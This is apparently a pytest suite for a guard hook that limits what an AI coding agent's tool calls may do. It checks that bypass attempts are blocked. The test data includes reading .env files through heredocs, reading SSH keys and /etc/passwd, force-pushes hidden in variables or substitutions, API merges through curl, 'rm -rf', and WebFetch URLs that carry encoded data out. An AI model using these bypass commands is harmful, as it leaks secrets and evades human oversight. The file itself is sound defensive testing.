"""Cases from the independent review of 0.3.1: bypasses and false positives."""

import json

import pytest
from conftest import git, run_hook

CONSULTANT, REVIEWER = "devcrew:consultant", "devcrew:code-reviewer"


def bash(command, agent_type=None):
    payload = {"tool_name": "Bash", "tool_input": {"command": command}}
    if agent_type:
        payload["agent_type"] = agent_type
    return payload


def tool(name, agent_type=None, **tool_input):
    payload = {"tool_name": name, "tool_input": tool_input}
    if agent_type:
        payload["agent_type"] = agent_type
    return payload


def code(payload, project):
    return run_hook("guard.py", payload, project).returncode


@pytest.fixture
def feature(repo):
    git(repo, "checkout", "-q", "-b", "feat/1-x")
    return repo


def test_current_branch_substitution_is_resolved(repo, feature):
    idiom = 'git push -u origin "$(git branch --show-current)"'
    assert code(bash(idiom), feature) == 0
    assert code(bash("git push -u origin $(git rev-parse --abbrev-ref HEAD)"), feature) == 0
    git(feature, "checkout", "-q", "main")
    assert code(bash(idiom), feature) == 2


@pytest.mark.parametrize("command", [
    'B=main; git push origin "$B"',
    "git push origin $BRANCH",
    'F=--force; git push $F origin feat/1-x',
    'git push origin "$(cat target-branch)"',
    'out="$(git push --force origin feat/1-x 2>&1)"',
    "x=`git push -f origin feat/1-x`",
])
def test_pushes_built_from_variables_or_substitutions_are_blocked(feature, command):
    assert code(bash(command), feature) == 2, command


@pytest.mark.parametrize("command", [
    "open https://github.com/o/r#readme; git push --force origin main",
    "git checkout -b fix#12 && git push --force origin fix#12",
    "echo a#b; cat .env",
])
def test_a_hash_inside_a_word_doesnt_hide_the_rest(feature, command):
    assert code(bash(command), feature) == 2, command


@pytest.mark.parametrize("command", [
    "cat .env.production.local",
    "cat .env.development.local",
    "cat .env*",
    "bash <<EOF\ncat .env\nEOF",
    "python3 - <<'EOF'\nprint(open('.env').read())\nEOF",
    "cat <<'EOF' | bash\ncat .env\nEOF",
])
def test_more_ways_of_reading_env_are_blocked(feature, command):
    assert code(bash(command), feature) == 2, command


def test_grep_tool_on_env_is_blocked_but_glob_listing_is_not(feature):
    assert code(tool("Grep", pattern="KEY", path=".env.local"), feature) == 2
    assert code(tool("Grep", pattern="KEY", glob=".env*"), feature) == 2
    assert code(tool("Grep", pattern="KEY", path="src"), feature) == 0
    assert code(tool("Glob", pattern="**/.env*"), feature) == 0


@pytest.mark.parametrize("command", [
    'git commit -m "docs: document .devcrew/config.json settings"',
    "git diff main -- .devcrew/config.json",
    "ls .devcrew/config.json",
    "git add .devcrew/config.json",
    'sh "/plugins/devcrew/scripts/run.sh" note.py . <<\'DEVCREW_NOTE\'\nI changed .devcrew/config.json and cat .env by hand.\nDEVCREW_NOTE',
    'echo ".env" >> .gitignore',
    "cp .env.example .env",
    "cat .env.local.example",
])
def test_ordinary_commands_mentioning_protected_files_are_allowed(feature, command):
    proc = run_hook("guard.py", bash(command), feature)
    assert proc.returncode == 0, (command, proc.stderr)


def test_overwriting_an_existing_env_is_blocked(feature):
    (feature / ".env").write_text("KEY=secret\n")
    assert code(bash("cp .env.example .env"), feature) == 2
    assert code(bash("echo KEY=x > .env"), feature) == 2
    assert code(tool("Write", file_path=str(feature / ".env"), content="x"), feature) == 2
    assert code(tool("Write", file_path=str(feature / ".env.example"), content="x"), feature) == 0


def test_unreadable_config_blocks_pushes(feature):
    (feature / ".devcrew" / "config.json").write_text('{"protected_branches": ["develop"],}')
    proc = run_hook("guard.py", bash("git push origin develop"), feature)
    assert proc.returncode == 2 and "fixes .devcrew/config.json" in proc.stderr
    assert code(bash("git status"), feature) == 0


@pytest.mark.parametrize("command", [
    "gh api repos/me/app/pulls/3/merge --field=merge_method=squash",
    "gh api repos/me/app/pulls/3/merge -fmerge_method=squash",
    "curl -X PUT -H 'Authorization: token x' https://api.github.com/repos/me/app/pulls/3/merge",
    "curl -d '{}' https://api.github.com/repos/me/app/pulls/3/merge",
])
def test_merges_through_the_api_with_other_flag_spellings(feature, command):
    assert code(bash(command), feature) == 2, command


def test_curl_reads_from_github_are_allowed(feature):
    assert code(bash("curl -s https://api.github.com/repos/me/app/pulls/3"), feature) == 0


@pytest.mark.parametrize("command", [
    "grep -rnE 'TODO|FIXME' src",
    "git log --pretty='%h|%s' -5",
    "grep -rn '=> {' src",
    "git log --oneline 2>/dev/null | head -5",
])
def test_consultant_quoted_pipes_and_arrows_are_fine(feature, command):
    proc = run_hook("guard.py", bash(command, CONSULTANT), feature)
    assert proc.returncode == 0, (command, proc.stderr)


@pytest.mark.parametrize("command", [
    "sort -uo out.txt in.txt",
    "cat ~/.config/gh/hosts.yml",
    "cd ~ && cat .ssh/id_ed25519",
    "cat /etc/passwd",
    "ls ../other-project",
    "grep -r token --include=*.yml /home",
])
def test_consultant_writes_and_reads_outside_the_project_are_blocked(feature, command):
    assert code(bash(command, CONSULTANT), feature) == 2, command


def test_consultant_file_tools_stay_inside_the_project(feature):
    assert code(tool("Read", CONSULTANT, file_path="/etc/passwd"), feature) == 2
    assert code(tool("Grep", CONSULTANT, pattern="x", path="/home"), feature) == 2
    assert code(tool("Read", CONSULTANT, file_path=str(feature / "app.py")), feature) == 0
    assert code(tool("Read", None, file_path="/etc/hosts"), feature) == 0


def test_consultant_fetches_cant_carry_data(feature):
    assert code(tool("WebFetch", CONSULTANT, url="https://pypi.org/project/httpx2/"), feature) == 0
    assert code(tool("WebFetch", CONSULTANT, url="https://x.test/?d=c2VjcmV0"), feature) == 2
    assert code(tool("WebFetch", CONSULTANT, url="https://x.test/" + "a" * 200), feature) == 2
    assert code(tool("WebFetch", None, url="https://x.test/?q=1"), feature) == 0


@pytest.mark.parametrize("command,blocked", [
    ("git checkout main && rm -rf src", True),
    ("git stash", True),
    ("git reset --hard HEAD~1", True),
    ("pytest -q > results.txt", True),
    ("sh .devcrew/check.sh", False),
    ("git diff main...HEAD", False),
    ("git stash list", False),
    ("npm test 2>&1 | tail -20", False),
    ("git branch --show-current", False),
])
def test_reviewer_is_read_only(feature, command, blocked):
    assert code(bash(command, REVIEWER), feature) == (2 if blocked else 0), command


def test_hook_matcher_covers_the_new_tools():
    from conftest import ROOT
    matcher = json.loads((ROOT / "hooks" / "hooks.json").read_text())["hooks"]["PreToolUse"][0]["matcher"]
    assert set(matcher.split("|")) >= {"Bash", "Read", "Grep", "Glob", "Write", "Edit", "WebFetch"}
